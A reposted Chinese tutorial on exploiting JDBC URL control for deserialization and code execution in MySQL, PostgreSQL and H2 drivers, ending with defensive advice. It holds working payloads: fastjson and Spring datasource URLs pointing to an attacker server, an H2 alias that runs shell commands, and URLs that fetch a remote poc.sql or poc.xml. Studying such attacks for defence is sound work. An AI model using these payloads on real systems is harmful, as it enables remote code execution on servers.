---
title: "JDBC反序列化如何在实战中进行决策以及利用"
slug: gbsy9f3xe9lunxwi
doc_id: 286446586
category: "漏洞研究"
path: "漏洞研究 / 组件 / jdbc"
created: 2026-09-26 05:06
updated: 2026-09-28 06:41
words: 19913
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/gbsy9f3xe9lunxwi
---
**转载**

[**https://mp.weixin.qq.com/s/w_OXOz946NOCoBzNavFyng**](https://mp.weixin.qq.com/s/w_OXOz946NOCoBzNavFyng)

## <font style="color:rgb(52, 73, 94);">1. 利用场景总览</font>
### <font style="color:rgb(52, 73, 94);">1.1 什么时候用（攻击场景定位）</font>
<font style="color:rgb(52, 73, 94);">JDBC 反序列化的核心前置条件是：</font>**<font style="color:rgb(52, 73, 94);">攻击者能控制传给 </font>**`**<font style="color:rgb(233, 105, 0);">DriverManager.getConnection()</font>**`**<font style="color:rgb(52, 73, 94);"> / DataSource 的 JDBC URL（connection string）</font>**<font style="color:rgb(52, 73, 94);">。出现这种情况的典型入口：</font>

| **<font style="color:rgb(52, 73, 94);">入口</font>** | **<font style="color:rgb(52, 73, 94);">说明</font>** |
| --- | --- |
| **<font style="color:rgb(52, 73, 94);">fastjson autoType</font>** | <font style="color:rgb(52, 73, 94);">最经典。</font>`<font style="color:rgb(233, 105, 0);">@type</font>`<font style="color:rgb(52, 73, 94);"> 指定 </font>`<font style="color:rgb(233, 105, 0);">JdbcRowSetImpl</font>`<font style="color:rgb(52, 73, 94);">，</font>`<font style="color:rgb(233, 105, 0);">dataSourceName</font>`<font style="color:rgb(52, 73, 94);"> 可控即等于 JDBC URL 可控</font> |
| **<font style="color:rgb(52, 73, 94);">配置注入</font>** | `<font style="color:rgb(233, 105, 0);">application.yml</font>`<br/><font style="color:rgb(52, 73, 94);">、Druid/Nacos 配置、SnakeYAML、Spring Boot 配置解析点被控制</font> |
| **<font style="color:rgb(52, 73, 94);">框架自带 JDBC URL 参数透传</font>** | <font style="color:rgb(52, 73, 94);">一些工具/框架允许用户填"数据库连接"字段，未过滤</font> |


### <font style="color:rgb(52, 73, 94);">1.2 其他数据源可被控制的场景</font>
| **<font style="color:rgb(52, 73, 94);">类别</font>** | **<font style="color:rgb(52, 73, 94);">场景</font>** |
| --- | --- |
| <font style="color:rgb(52, 73, 94);">反序列化入口</font> | <font style="color:rgb(52, 73, 94);">fastjson </font>`<font style="color:rgb(233, 105, 0);">JdbcRowSetImpl</font>`<font style="color:rgb(52, 73, 94);">（最经典）、Jackson polymorphic、XStream/hessian/kryo（</font>`<font style="color:rgb(233, 105, 0);">dataSourceName</font>`<font style="color:rgb(52, 73, 94);"> 可控）</font> |
| <font style="color:rgb(52, 73, 94);">配置注入</font> | <font style="color:rgb(52, 73, 94);">Spring </font>`<font style="color:rgb(233, 105, 0);">application.yml</font>`<font style="color:rgb(52, 73, 94);">/</font>`<font style="color:rgb(233, 105, 0);">application.properties</font>`<font style="color:rgb(52, 73, 94);">、Spring Cloud Config / Nacos / Apollo、Druid </font>`<font style="color:rgb(233, 105, 0);">connection-properties</font>`<font style="color:rgb(52, 73, 94);">、SnakeYAML、SpEL/EL</font> |
| <font style="color:rgb(52, 73, 94);">框架透传</font> | <font style="color:rgb(52, 73, 94);">Spring Boot DataSource、MyBatis/MyBatis-Plus 动态数据源、ShardingSphere </font>`<font style="color:rgb(233, 105, 0);">dataSource.url</font>`<font style="color:rgb(52, 73, 94);">、HikariCP/Druid </font>`<font style="color:rgb(233, 105, 0);">jdbcUrl</font>`<font style="color:rgb(52, 73, 94);">、JDBC URL 参数 </font>`<font style="color:rgb(233, 105, 0);">&</font>`<font style="color:rgb(52, 73, 94);"> 注入</font> |
| <font style="color:rgb(52, 73, 94);">其他驱动</font> | <font style="color:rgb(52, 73, 94);">H2 Console（8082）、PostgreSQL </font>`<font style="color:rgb(233, 105, 0);">socketFactory</font>`<font style="color:rgb(52, 73, 94);">/</font>`<font style="color:rgb(233, 105, 0);">sslfactory</font>` |


---

## <font style="color:rgb(52, 73, 94);">2. 攻击链</font>
### <font style="color:rgb(52, 73, 94);">2.1 完整结构</font>
```plain
┌────────── 第一段：JDBC 反序列化（投递通道）──────────┐
│  URL 参数 → 驱动反序列化 readObject() → 读出字节对象  │
└────────── 第二段：gadget 链（真正的炸药）────────────┘
   readObject() 读出的对象 → 触发 gadget 链（CC/CB/URLDNS...）
   → Runtime.exec() / JNDI / DNS 探测 → RCE
```

**<font style="color:rgb(52, 73, 94);">第一段是"通道"，第二段才是"炸药"</font>**<font style="color:rgb(52, 73, 94);">。JDBC 反序列化只保证"有字节被 </font>`<font style="color:rgb(233, 105, 0);">readObject()</font>`<font style="color:rgb(52, 73, 94);">"，能否变成 RCE 全看第二段的 gadget 链 + JDK/classpath 环境。</font>

<font style="color:rgb(52, 73, 94);">完整攻击条件叠加：</font>

```plain
① URL 可控（数据源配置被控 / 参数注入）
② 驱动版本匹配（MySQL 5.1.x 或 8.0.x 参数对 / PG 见 2.2.4 节版本差异）
③ 恶意 server 返回 AC ED 00 05 BLOB payload
④ classpath 有可用的 gadget 链（CC3.x / CB / 纯 JDK）
⑤ JDK 版本不影响 JNDI 链（≥8u191 时 JNDI 失效，靠本地 gadget）
⑥ 命令能执行且能被观察到（出网/回显）
```

<font style="color:rgb(52, 73, 94);">缺一个，链路就断。</font>

### <font style="color:rgb(52, 73, 94);">2.2 数据源配置</font>
#### <font style="color:rgb(52, 73, 94);">MySQL  —— interceptor 触发链路</font>
```plain
// 5.1.x 写法：statementInterceptors
jdbc:mysql://attacker:3306/db?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor
// 8.0.x 写法：queryInterceptors（包名/接口全变）
jdbc:mysql://attacker:3306/db?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
```

```plain
连接建立 → 执行任意 SQL（驱动初始化自带 SELECT @@session...）
  → preProcess(): 先 SHOW SESSION STATUS 存 preExecuteValues
  → SQL 执行
  → postProcess(): 再 SHOW SESSION STATUS 存 postExecuteValues
  → 逐行 rs.getObject(2) 拿第二列(Variable_value)
      → 值以 AC ED 00 05 开头 且 autoDeserialize=true
      → ObjectInputStream.readObject()  ← 反序列化点
```

<font style="color:rgb(52, 73, 94);">源码依据：</font>

+ <font style="color:rgb(52, 73, 94);">5.1.47 </font>`<font style="color:rgb(233, 105, 0);">ServerStatusDiffInterceptor.postProcess</font>`<font style="color:rgb(52, 73, 94);"> → </font>`<font style="color:rgb(233, 105, 0);">Util.resultSetToMap</font>`<font style="color:rgb(52, 73, 94);"> → </font>`<font style="color:rgb(233, 105, 0);">rs.getObject(2)</font>`
+ <font style="color:rgb(52, 73, 94);">8.0.13 </font>`<font style="color:rgb(233, 105, 0);">ResultSetImpl.getObject()</font>`<font style="color:rgb(52, 73, 94);"> 反序列化分支（BLOB/VARBINARY 类型）：</font>

```plain
case BINARY: case VARBINARY: case TINYBLOB: case MEDIUMBLOB: case LONGBLOB: case BLOB:
    if (field.isBinary() || field.isBlob()) {
        if (autoDeserialize) {
            if (data[0]==0xAC && data[1]==0xED) {   
                ObjectInputStream objIn = new ObjectInputStream(...);
                objIn.readObject();
```

#### <font style="color:rgb(52, 73, 94);">MySQL JDBC</font>
| **<font style="color:rgb(52, 73, 94);">驱动版本</font>** | **<font style="color:rgb(52, 73, 94);">interceptor 类名</font>** | **<font style="color:rgb(52, 73, 94);">URL 参数名</font>** | **<font style="color:rgb(52, 73, 94);">反序列化落点</font>** |
| --- | --- | --- | --- |
| <font style="color:rgb(52, 73, 94);">5.1.x</font> | `<font style="color:rgb(233, 105, 0);">com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor</font>` | `<font style="color:rgb(233, 105, 0);">statementInterceptors</font>` | `<font style="color:rgb(233, 105, 0);">getObjectDeserializingIfNeeded</font>`<br/><font style="color:rgb(52, 73, 94);">（对 VARCHAR 也反序列化）</font> |
| <font style="color:rgb(52, 73, 94);">8.0.0~8.0.32</font> | `<font style="color:rgb(233, 105, 0);">com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor</font>` | `<font style="color:rgb(233, 105, 0);">queryInterceptors</font>` | `<font style="color:rgb(233, 105, 0);">ResultSetImpl</font>`<br/><font style="color:rgb(52, 73, 94);"> switch 里 </font>**<font style="color:rgb(52, 73, 94);">VARCHAR 走 getString</font>**<font style="color:rgb(52, 73, 94);">，只有 BLOB 才反序列化</font> |
| <font style="color:rgb(52, 73, 94);">8.0.33</font> | <font style="color:rgb(52, 73, 94);">类仍存在（</font>`<font style="color:rgb(233, 105, 0);">src/main/user-impl</font>`<font style="color:rgb(52, 73, 94);">）</font> | `<font style="color:rgb(233, 105, 0);">queryInterceptors</font>` | <font style="color:rgb(52, 73, 94);">同 8.0.x，需显式配置 + BLOB 列</font> |


+ **<font style="color:rgb(52, 73, 94);">MySQL 服务端版本完全无关</font>**

<font style="color:rgb(52, 73, 94);">：驱动只读握手包里的版本字符串，恶意 server 声明 </font>`<font style="color:rgb(233, 105, 0);">5.7.16</font>`<font style="color:rgb(52, 73, 94);"> 即可绕过 </font>`<font style="color:rgb(233, 105, 0);">versionMeetsMinimum(5,0,2)</font>`<font style="color:rgb(52, 73, 94);">（5.1.47 </font>`<font style="color:rgb(233, 105, 0);">MysqlIO.java:1054</font>`<font style="color:rgb(52, 73, 94);">）。</font>

+ **<font style="color:rgb(52, 73, 94);">服务端返回格式是硬条件</font>**

<font style="color:rgb(52, 73, 94);">：</font>`<font style="color:rgb(233, 105, 0);">SHOW SESSION STATUS</font>`<font style="color:rgb(52, 73, 94);"> 第二列必须声明为 </font>**<font style="color:rgb(52, 73, 94);">BLOB/VARBINARY</font>**<font style="color:rgb(52, 73, 94);">（</font>`<font style="color:rgb(233, 105, 0);">field.isBinary()||isBlob()</font>`<font style="color:rgb(52, 73, 94);"> 为 true），payload 字节以 </font>`<font style="color:rgb(233, 105, 0);">AC ED</font>`<font style="color:rgb(52, 73, 94);"> 开头；若声明为 VARCHAR → 驱动 </font>`<font style="color:rgb(233, 105, 0);">getString()</font>`<font style="color:rgb(52, 73, 94);"> 直接返回，</font>**<font style="color:rgb(52, 73, 94);">不反序列化</font>**<font style="color:rgb(52, 73, 94);">  
</font>

<font style="color:rgb(52, 73, 94);">依赖:</font>

```plain
目标驱动版本决定了 URL 里的参数名(statementInterceptors vs queryInterceptors) -->
        <dependency>
            <groupId>mysql</groupId>
            <artifactId>mysql-connector-java</artifactId>
            <version>8.0.19</version>
        </dependency>
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
```

<font style="color:rgb(52, 73, 94);">测试</font><font style="color:rgb(52, 73, 94);">:</font>

```plain
import java.sql.*;
public class Main {
    public static void main(String[] args) throws Exception {
        String url = "jdbc:mysql://127.0.0.1:61071/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=deser_CC31_calc";
        try {
            Class.forName("com.mysql.jdbc.Driver");
            DriverManager.getConnection(url);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

payload:

```plain
jdbc:mysql://127.0.0.1:12821/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=deser_CC31_calc
```

#### <font style="color:rgb(52, 73, 94);">利用工具-</font><font style="color:rgb(255, 0, 0);">fake-mysql-gui-0.0.4.jar</font>
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1790399179910-24246932-5b4a-4a4c-8992-09c2c3e2b33d.png)

#### <font style="color:rgb(52, 73, 94);">PostgreSQL JDBC（CVE-2022-21724）</font>
**<font style="color:rgb(52, 73, 94);">触发链（本地复现代码实际走的这条）</font>**

```plain
恶意 JDBC URL:
  jdbc:postgresql://127.0.0.1:34432/test/?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://attacker/poc.xml
        │
        ▼
DriverManager.getConnection(url)
  → SocketFactoryFactory.getSocketFactory(Properties)      
  → ObjectFactory.instantiate(classname, info, tryString=true, stringarg=socketFactoryArg)
      → Class.forName("org.springframework.context.support.ClassPathXmlApplicationContext")
      → 构造器三选一: (Properties) → (String) → 无参       
      → ctor.newInstance("http://attacker/poc.xml")       
          → ClassPathXmlApplicationContext(String) 内部加载远程 XML
              → XML 里 <bean> 定义(如 ProcessBuilder + init-method) 被 Spring 解析
              → 触发命令执行 → RCE ✅
```

<font style="color:rgb(52, 73, 94);">其他注意：</font>

+ **<font style="color:rgb(52, 73, 94);">classpath 必须有 spring-context</font>**

<font style="color:rgb(52, 73, 94);">（</font>`<font style="color:rgb(233, 105, 0);">ClassPathXmlApplicationContext</font>`<font style="color:rgb(52, 73, 94);">）；</font>

+ <font style="color:rgb(52, 73, 94);">参数名大小写敏感（</font>`<font style="color:rgb(233, 105, 0);">socketFactory</font>`<font style="color:rgb(52, 73, 94);">/</font>`<font style="color:rgb(233, 105, 0);">socketFactoryArg</font>`<font style="color:rgb(52, 73, 94);">）；</font>
+ <font style="color:rgb(52, 73, 94);">实例化发生在连接建立阶段（</font>`<font style="color:rgb(233, 105, 0);">ConnectionFactoryImpl.tryConnect</font>`<font style="color:rgb(52, 73, 94);">），</font>**<font style="color:rgb(52, 73, 94);">不需要真正连上 PG 服务端</font>**<font style="color:rgb(52, 73, 94);">（恶意 XML 是否可达即可）。</font>

依赖:

```plain
<dependency>
            <groupId>org.postgresql</groupId>
            <artifactId>postgresql</artifactId>
            <version>42.2.24</version>
        </dependency>
        <dependency>
            <groupId>org.springframework</groupId>
            <artifactId>spring-context</artifactId>
            <version>5.3.20</version>
        </dependency>
```

测试:

```plain
public class PostgresDataSourceDemo {
     * 恶意 JDBC URL —— 模拟攻击者在数据源配置里填的值。
     * socketFactoryArg 需指向攻击者托管的 poc.xml
     */
    private static final String MALICIOUS_URL =
            "jdbc:postgresql://127.0.0.1:18851/test/?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://127.0.0.1:18851/pSCenFFo.xml";
    public static void main(String[] args) throws Exception {
        System.out.println("[*] 模拟攻击者控制数据源配置 -> 触发 PostgreSQL 连接");
        String url = (args.length > 0 && !args[0].isEmpty()) ? args[0] : MALICIOUS_URL;
        System.out.println("[*] 填入恶意 dataSourceName:");
        System.out.println("    " + url);
        try {
            Class.forName("org.postgresql.Driver");
            DriverManager.getConnection(url);
            System.out.println("[!] 连接成功");
        } catch (Exception e) {
            System.out.println("[!] 连接异常（预期内：未托管远程 XML / 无 spring-context / 无 PG server）:");
            e.printStackTrace();
        }
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1790399179950-19523a9e-6de7-47a2-a91d-81bfb3bf6272.png)

#### <font style="color:rgb(52, 73, 94);">H2</font>
<font style="color:rgb(52, 73, 94);">H2 是</font>**<font style="color:rgb(52, 73, 94);">纯 Java 嵌入式关系型数据库</font>**<font style="color:rgb(52, 73, 94);">（内存/文件模式，</font>`<font style="color:rgb(233, 105, 0);">jdbc:h2:mem:test</font>`<font style="color:rgb(52, 73, 94);">），SQL 图灵完备。三类利用：</font>

```plain
CREATE ALIAS IF NOT EXISTS SHELLEXEC AS
'String shellexec(String cmd) throws java.io.IOException { java.lang.Runtime.getRuntime().exec(cmd); return ""; }';
CALL SHELLEXEC('calc');
jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://attacker/poc.sql'
```

| **<font style="color:rgb(52, 73, 94);">维度</font>** | **<font style="color:rgb(52, 73, 94);">MySQL/PG</font>** | **<font style="color:rgb(52, 73, 94);">H2</font>** |
| --- | --- | --- |
| <font style="color:rgb(52, 73, 94);">本质</font> | <font style="color:rgb(52, 73, 94);">反序列化（驱动 readObject）</font> | <font style="color:rgb(52, 73, 94);">代码执行（ALIAS）/ JNDI</font> |
| <font style="color:rgb(52, 73, 94);">触发前提</font> | <font style="color:rgb(52, 73, 94);">URL 可控 + 恶意 server</font> | <font style="color:rgb(52, 73, 94);">URL 可控 + 能提交 SQL，或 H2 Console 开放</font> |
| <font style="color:rgb(52, 73, 94);">常见入口</font> | <font style="color:rgb(52, 73, 94);">fastjson </font>`<font style="color:rgb(233, 105, 0);">JdbcRowSetImpl</font>`<font style="color:rgb(52, 73, 94);">、Druid</font> | <font style="color:rgb(52, 73, 94);">H2 Console（8082）、Spring 配置注入</font> |


### <font style="color:rgb(52, 73, 94);">2.3 攻击动作</font>
#### <font style="color:rgb(52, 73, 94);">恶意 MySQL server（Python 骨架）</font>
<font style="color:rgb(52, 73, 94);">协议 4 要点（对应源码）：</font>

1. <font style="color:rgb(52, 73, 94);">握手版本 ≥ 5.0.2（</font>`<font style="color:rgb(233, 105, 0);">versionMeetsMinimum(5,0,2)</font>`<font style="color:rgb(52, 73, 94);"> 硬门槛，写 </font>`<font style="color:rgb(233, 105, 0);">5.7.16</font>`<font style="color:rgb(52, 73, 94);">）；</font>
2. <font style="color:rgb(52, 73, 94);">连接后驱动自带初始化查询会触发 interceptor（</font>`<font style="color:rgb(233, 105, 0);">SELECT @@session.auto_increment_increment</font>`<font style="color:rgb(52, 73, 94);">）；</font>
3. <font style="color:rgb(52, 73, 94);">响应 </font>`<font style="color:rgb(233, 105, 0);">SHOW SESSION STATUS</font>`<font style="color:rgb(52, 73, 94);"> 时第二列 </font>`<font style="color:rgb(233, 105, 0);">Variable_value</font>`<font style="color:rgb(52, 73, 94);"> 必须声明 </font>**<font style="color:rgb(52, 73, 94);">BLOB/VARBINARY</font>**<font style="color:rgb(52, 73, 94);">；</font>
4. <font style="color:rgb(52, 73, 94);">行数据里放 ysoserial 字节（</font>`<font style="color:rgb(233, 105, 0);">AC ED 00 05</font>`<font style="color:rgb(52, 73, 94);"> 开头）。</font>

#### <font style="color:rgb(52, 73, 94);">投递 payload</font>
**<font style="color:rgb(52, 73, 94);">fastjson 版</font>**<font style="color:rgb(52, 73, 94);">：</font>

```plain
{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "jdbc:mysql://attacker:3306/db?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor",
  "autoCommit": true
}
```

**<font style="color:rgb(52, 73, 94);">Spring 配置版</font>**<font style="color:rgb(52, 73, 94);">：</font>

```plain
spring:
  datasource:
    driver-class-name: com.mysql.jdbc.Driver
    url: jdbc:mysql://attacker:3306/db?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor
```

**<font style="color:rgb(52, 73, 94);">纯 JDBC 客户端（本地复现用，模拟 数据源配置）</font>**<font style="color:rgb(52, 73, 94);">：</font>

```plain
String url = "jdbc:mysql://127.0.0.1:61071/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=deser_CC31_calc";
Class.forName("com.mysql.jdbc.Driver");
DriverManager.getConnection(url);
```

---

## <font style="color:rgb(52, 73, 94);">3. 与 JDK / gadget 链关系</font>
### <font style="color:rgb(52, 73, 94);">3.1 为什么"JDK 版本挂钩" —— 三个层面</font>
1. **<font style="color:rgb(52, 73, 94);">gadget 链依赖 JDK 内部类</font>**

<font style="color:rgb(52, 73, 94);">：CC/CB 中转依赖第三方库，但终点往往要 JDK 的 </font>`<font style="color:rgb(233, 105, 0);">Runtime</font>`<font style="color:rgb(52, 73, 94);"> 等；纯 JDK 链（URLDNS）只靠 JDK 内置类，也受 JDK 版本影响（类增删/行为变化）。</font>

2. **<font style="color:rgb(52, 73, 94);">JDK 9+ / 8u191+ 引入 </font>**`**<font style="color:rgb(233, 105, 0);">ObjectInputFilter</font>**`

<font style="color:rgb(52, 73, 94);">：可设反序列化黑白名单（默认不启用，需显式 </font>`<font style="color:rgb(233, 105, 0);">setObjectInputFilter</font>`<font style="color:rgb(52, 73, 94);">）。</font>

3. **<font style="color:rgb(52, 73, 94);">JNDI 注入受 JDK 版本严格限制</font>**

<font style="color:rgb(52, 73, 94);">（最直接体现）：</font>

| **<font style="color:rgb(52, 73, 94);">JDK 版本</font>** | **<font style="color:rgb(52, 73, 94);">JNDI 注入能力</font>** |
| --- | --- |
| <font style="color:rgb(52, 73, 94);">< 8u191 / < 7u201 / < 6u211</font> | <font style="color:rgb(52, 73, 94);">远程加载 class（LDAP/RMI 返回远程恶意类）→ RCE</font> |
| <font style="color:rgb(52, 73, 94);">≥ 8u191 / ≥ 7u201 / ≥ 6u211</font> | <font style="color:rgb(52, 73, 94);">远程加载 class 被禁用（</font>`<font style="color:rgb(233, 105, 0);">com.sun.jndi.ldap.object.trustURLCodebase=false</font>`<font style="color:rgb(52, 73, 94);">）→ 只能靠"返回反序列化对象 + 本地 gadget"</font> |


### <font style="color:rgb(52, 73, 94);">3.2 常见 gadget 链选择（取决于目标 classpath）</font>
| **<font style="color:rgb(52, 73, 94);">Gadget 链</font>** | **<font style="color:rgb(52, 73, 94);">需要的库</font>** | **<font style="color:rgb(52, 73, 94);">触发终点</font>** | **<font style="color:rgb(52, 73, 94);">备注</font>** |
| --- | --- | --- | --- |
| <font style="color:rgb(52, 73, 94);">CC1</font> | <font style="color:rgb(52, 73, 94);">commons-collections 3.x</font> | `<font style="color:rgb(233, 105, 0);">InvokerTransformer</font>`<br/><font style="color:rgb(52, 73, 94);"> → </font>`<font style="color:rgb(233, 105, 0);">Runtime.exec</font>` | <font style="color:rgb(52, 73, 94);">经典</font> |
| <font style="color:rgb(52, 73, 94);">CC6</font> | <font style="color:rgb(52, 73, 94);">commons-collections 3.x</font> | `<font style="color:rgb(233, 105, 0);">LazyMap</font>`<br/><font style="color:rgb(52, 73, 94);"> + </font>`<font style="color:rgb(233, 105, 0);">InvokerTransformer</font>` | <font style="color:rgb(52, 73, 94);">最常用（稳定）</font> |
| <font style="color:rgb(52, 73, 94);">CC4</font> | <font style="color:rgb(52, 73, 94);">commons-collections 4.x</font> | `<font style="color:rgb(233, 105, 0);">TiedMapEntry</font>`<br/><font style="color:rgb(52, 73, 94);"> + </font>`<font style="color:rgb(233, 105, 0);">InvokerTransformer</font>` | <font style="color:rgb(52, 73, 94);">4.x 专属</font> |
| <font style="color:rgb(52, 73, 94);">CB1</font> | <font style="color:rgb(52, 73, 94);">commons-beanutils + commons-collections 3.1+</font> | `<font style="color:rgb(233, 105, 0);">BeanComparator</font>`<br/><font style="color:rgb(52, 73, 94);"> → </font>`<font style="color:rgb(233, 105, 0);">Runtime.exec</font>` | <font style="color:rgb(52, 73, 94);">很多框架自带 CB</font> |
| <font style="color:rgb(52, 73, 94);">URLDNS</font> | <font style="color:rgb(52, 73, 94);">纯 JDK</font> | `<font style="color:rgb(233, 105, 0);">java.net.URL.hashCode</font>`<br/><font style="color:rgb(52, 73, 94);"> → DNS 探测</font> | <font style="color:rgb(52, 73, 94);">无第三方依赖，只能探测不能直接 RCE</font> |
| <font style="color:rgb(52, 73, 94);">JNDI</font> | <font style="color:rgb(52, 73, 94);">纯 JDK</font> | `<font style="color:rgb(233, 105, 0);">InitialContext.lookup</font>`<br/><font style="color:rgb(52, 73, 94);"> → 远程类/反序列化</font> | <font style="color:rgb(52, 73, 94);">受 JDK 版本限制</font> |


**<font style="color:rgb(52, 73, 94);">实战判断</font>**<font style="color:rgb(52, 73, 94);">：</font>

+ <font style="color:rgb(52, 73, 94);">目标 classpath 有 commons-collections 3.x → </font>**<font style="color:rgb(52, 73, 94);">CC6</font>**<font style="color:rgb(52, 73, 94);">；</font>
+ <font style="color:rgb(52, 73, 94);">有 commons-beanutils（Spring 全家桶基本都有）→ </font>**<font style="color:rgb(52, 73, 94);">CB1</font>**<font style="color:rgb(52, 73, 94);">；</font>
+ <font style="color:rgb(52, 73, 94);">纯 JDK 环境（无第三方库）→ 只能 </font>**<font style="color:rgb(52, 73, 94);">URLDNS（探测）</font>**<font style="color:rgb(52, 73, 94);"> 或 </font>**<font style="color:rgb(52, 73, 94);">JNDI</font>**<font style="color:rgb(52, 73, 94);">（受版本限制）；</font>
+ <font style="color:rgb(52, 73, 94);">反序列化时 </font>`<font style="color:rgb(233, 105, 0);">readObject()</font>`<font style="color:rgb(52, 73, 94);"> 遇到 gadget 类不在 classpath → </font>**<font style="color:rgb(52, 73, 94);">ClassNotFoundException</font>**<font style="color:rgb(52, 73, 94);">（链路断）。</font>

---

## <font style="color:rgb(52, 73, 94);">4. 防御建议</font>
1. **<font style="color:rgb(52, 73, 94);">URL 参数白名单</font>**

<font style="color:rgb(52, 73, 94);">：封装 JDBC 连接层，禁止用户参数覆盖 </font>`<font style="color:rgb(233, 105, 0);">autoDeserialize</font>`<font style="color:rgb(52, 73, 94);">、</font>`<font style="color:rgb(233, 105, 0);">queryInterceptors</font>`<font style="color:rgb(52, 73, 94);">、</font>`<font style="color:rgb(233, 105, 0);">statementInterceptors</font>`<font style="color:rgb(52, 73, 94);">、</font>`<font style="color:rgb(233, 105, 0);">socketFactory</font>`<font style="color:rgb(52, 73, 94);">、</font>`<font style="color:rgb(233, 105, 0);">sslfactory</font>`<font style="color:rgb(52, 73, 94);">、</font>`<font style="color:rgb(233, 105, 0);">detectCustomCollations</font>`<font style="color:rgb(52, 73, 94);"> 等危险项。</font>

2. **<font style="color:rgb(52, 73, 94);">fastjson</font>**

<font style="color:rgb(52, 73, 94);">：升级 ≥ 1.2.83（或换 </font>`<font style="color:rgb(233, 105, 0);">fastjson2</font>`<font style="color:rgb(52, 73, 94);">），默认关 autoType，绝不全局开启 </font>`<font style="color:rgb(233, 105, 0);">autoTypeSupport</font>`<font style="color:rgb(52, 73, 94);">。</font>

3. **<font style="color:rgb(52, 73, 94);">数据库端口出网管控</font>**

<font style="color:rgb(52, 73, 94);">：限制 DB 端口到外部的连接（削弱"恶意 server"前提）。</font>

4. **<font style="color:rgb(52, 73, 94);">JDK 升级 ≥ 8u191</font>**

<font style="color:rgb(52, 73, 94);"> 并移除本地可用的危险 gadget 库（commons-collections 等）。</font>
